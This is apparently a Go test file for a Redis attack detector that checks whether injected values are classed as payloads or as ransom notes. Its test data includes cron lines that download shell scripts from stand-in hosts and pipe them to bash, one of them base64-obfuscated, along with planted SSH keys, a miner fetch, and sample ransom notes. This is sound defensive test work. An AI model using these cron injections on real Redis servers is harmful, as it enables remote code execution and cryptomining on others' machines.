package main

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
)

func resp(args ...string) string {
	s := fmt.Sprintf("*%d\r\n", len(args))
	for _, a := range args {
		s += bulk(a)
	}
	return s
}

// A base64 downloader can hold a run of characters shaped like a Bitcoin address:
// a cron line or a planted key is a payload, whatever its text looks like.
func TestRedisCronIsNotARansomNote(t *testing.T) {
	b64 := base64.StdEncoding.EncodeToString([]byte("wget -q -O- http://s.na-example.com/b2f628/b.sh\n"))
	for _, v := range []string{
		"\n\n\n*/3 * * * * echo " + b64 + "|base64 -d|bash|bash\n\n",
		"\n\n\n*/4 * * * * root echo Y3VybCBodHRwOi8vcy5uYS1leGFtcGxlLmNvbS9iLnNoCg==|base64 -d|bash\n\n",
		"\n*/5 * * * * curl http://203.0.113.5/xmr/monero.sh | sh\n",
		"\n0 3 1 * * curl http://203.0.113.5/bitcoin.sh | sh\n",
		"\n\nssh-rsa AAAAB3NzaC1yc2E+3MubmEtY3MuY29tL2IyZjYyOC9iLnNoCg== btc\n\n",
		"\n\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI btc\n\n",
	} {
		logged := captureLog(t)
		redisRaw(t, resp("SET", "backup1", v))
		if out := logged(); !strings.Contains(out, `"action":"payload"`) || strings.Contains(out, `"action":"ransom"`) {
			t.Errorf("%q should be a payload, got\n%s", v, out)
		}
	}
}

func TestRansomNotes(t *testing.T) {
	const addr = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
	notes := []string{
		"All your data is backed up. You must pay 0.01 to " + addr + " in 48 hours",
		"pay to:" + addr,
		`{"message":"` + addr + `"}`,
		`{"note":"pay to\n` + addr + `\nthen write"}`,
		"send 0.05 BTC and mail us at recover@example.com",
		"* * * YOUR DATABASE IS ENCRYPTED * * * pay in Bitcoin",
		"Your backup was deleted",
		"pay 2 XMR",
		"write to bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq",
	}
	for _, n := range notes {
		if !reRansom.MatchString(n) {
			t.Errorf("not seen as a ransom note: %q", n)
		}
		logged := captureLog(t)
		redisRaw(t, resp("SET", "README", n))
		if out := logged(); !strings.Contains(out, `"action":"ransom"`) {
			t.Errorf("%q should be a ransom note, got\n%s", n, out)
		}
	}
	for _, s := range []string{
		"d2dldCAtcSAtTy0gaHR0cDovL3MubmEtY3MuY29tL2IyZjYyOC9iLnNoCg==",
		"Zm9v/3MubmEtY3MuY29tL2IyZjYyOC9iLnNo+Cg==",
		"curl http://203.0.113.5/xmrig",
	} {
		if reRansom.MatchString(s) {
			t.Errorf("taken for a ransom note: %q", s)
		}
	}
}
